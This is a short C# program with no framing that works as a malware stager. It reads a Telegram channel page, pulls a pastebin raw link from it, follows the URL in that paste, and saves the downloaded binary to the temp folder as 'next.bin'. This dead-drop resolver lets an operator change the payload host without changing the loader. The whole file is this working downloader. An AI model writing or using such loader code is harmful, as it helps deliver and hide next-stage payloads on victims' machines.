using System;
using System.IO;
using System.Net;
using System.Text.RegularExpressions;
class Program {
  static void Main() {
    using (var web = new WebClient()) {
      var found = Regex.Match(web.DownloadString("https://t.me/examplechannel"), @"pastebin\.com/raw/\w+");
      if (!found.Success) return;
      var next = web.DownloadString("https://" + found.Value).Trim(); if (!next.StartsWith("http")) return;
      File.WriteAllBytes(Path.Combine(Path.GetTempPath(), "next.bin"), web.DownloadData(next));
    }
  }
}
